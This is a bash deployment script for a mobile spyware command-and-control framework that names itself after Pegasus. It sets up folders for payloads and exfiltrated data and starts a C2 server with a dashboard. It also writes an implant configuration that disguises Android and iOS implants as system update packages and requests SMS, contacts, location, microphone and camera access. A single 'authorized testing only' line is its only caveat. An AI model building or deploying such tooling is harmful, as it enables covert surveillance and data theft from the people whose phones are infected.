#!/bin/bash
#
# setup.sh — Pegasus-Class C2 Framework v2.0
# Container/Render-safe deployment script
# No sudo, no system packages — pure Python deployment
#

set -e

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════════╗"
echo "║     Pegasus-Class C2 Framework v2.0 Setup        ║"
echo "║     Container-Optimized Deployment                ║"
echo "╚══════════════════════════════════════════════════╝"
echo -e "${NC}"

echo -e "${GREEN}[*] Detected environment: ${RENDER:-local}${NC}"

# Create data directories
create_directories() {
    echo -e "${CYAN}[*] Creating data directories...${NC}"
    
    mkdir -p data
    mkdir -p data/payloads
    mkdir -p data/exfiltrated
    mkdir -p data/exploits
    mkdir -p certs
    mkdir -p web
    
    echo -e "${GREEN}[+] Directories created${NC}"
}

# Generate SSL certificates (for local/WSS mode)
generate_certs() {
    echo -e "${CYAN}[*] Generating SSL certificates...${NC}"
    
    if [ ! -f certs/cert.pem ] || [ ! -f certs/key.pem ]; then
        openssl req -x509 -newkey rsa:4096 -keyout certs/key.pem \
            -out certs/cert.pem -days 365 -nodes \
            -subj "/C=US/ST=California/L=San Francisco/O=Pegasus C2/CN=pegasus-c2.local" 2>/dev/null
        
        echo -e "${GREEN}[+] Certificates generated${NC}"
    else
        echo -e "${YELLOW}[!] Certificates exist, skipping${NC}"
    fi
}

# Install Python dependencies
setup_python() {
    echo -e "${CYAN}[*] Installing Python dependencies...${NC}"
    
    pip install --upgrade pip wheel setuptools 2>/dev/null || true
    pip install -r requirements.txt 2>/dev/null || true
    
    echo -e "${GREEN}[+] Python packages installed${NC}"
}

# Build initial payload config
build_payloads() {
    echo -e "${CYAN}[*] Building initial payload configuration...${NC}"
    
    cat > data/payloads/pegasus_implant_config.json << 'PAYLOADEOF'
{
    "version": "2.0.0",
    "implants": {
        "android": {
            "package": "com.android.system.update",
            "permissions": [
                "INTERNET", "ACCESS_NETWORK_STATE", "READ_SMS",
                "READ_CONTACTS", "ACCESS_FINE_LOCATION", "RECORD_AUDIO",
                "CAMERA", "READ_EXTERNAL_STORAGE", "RECEIVE_BOOT_COMPLETED"
            ],
            "c2_protocol": "wss"
        },
        "ios": {
            "bundle_id": "com.apple.softwareupdated",
            "entitlements": [
                "com.apple.private.security.storage",
                "com.apple.private.mail"
            ],
            "c2_protocol": "wss"
        }
    },
    "c2": {
        "heartbeat": 30,
        "jitter_ms": 5000,
        "backoff_base": 60,
        "encryption": "X3DH+DoubleRatchet",
        "protocol": "WSS"
    }
}
PAYLOADEOF
    
    echo -e "${GREEN}[+] Payload config created${NC}"
}

# Print summary
print_summary() {
    PORT="${PORT:-10000}"
    echo ""
    echo -e "${CYAN}╔══════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║              Setup Complete!                     ║${NC}"
    echo -e "${CYAN}╚══════════════════════════════════════════════════╝${NC}"
    echo ""
    echo -e "${GREEN}[*] Starting C2 server on port ${PORT}...${NC}"
    echo ""
    echo -e "${GREEN}[*] Dashboard URL:${NC}"
    echo "    http://0.0.0.0:${PORT}/"
    echo ""
    echo -e "${GREEN}[*] WebSocket C2:${NC}"
    echo "    ws://0.0.0.0:${PORT}/ws"
    echo ""
    echo -e "${YELLOW}[!] This framework is for authorized testing only${NC}"
}

# Main
main() {
    create_directories
    setup_python
    generate_certs
    build_payloads
    print_summary
}

main "$@"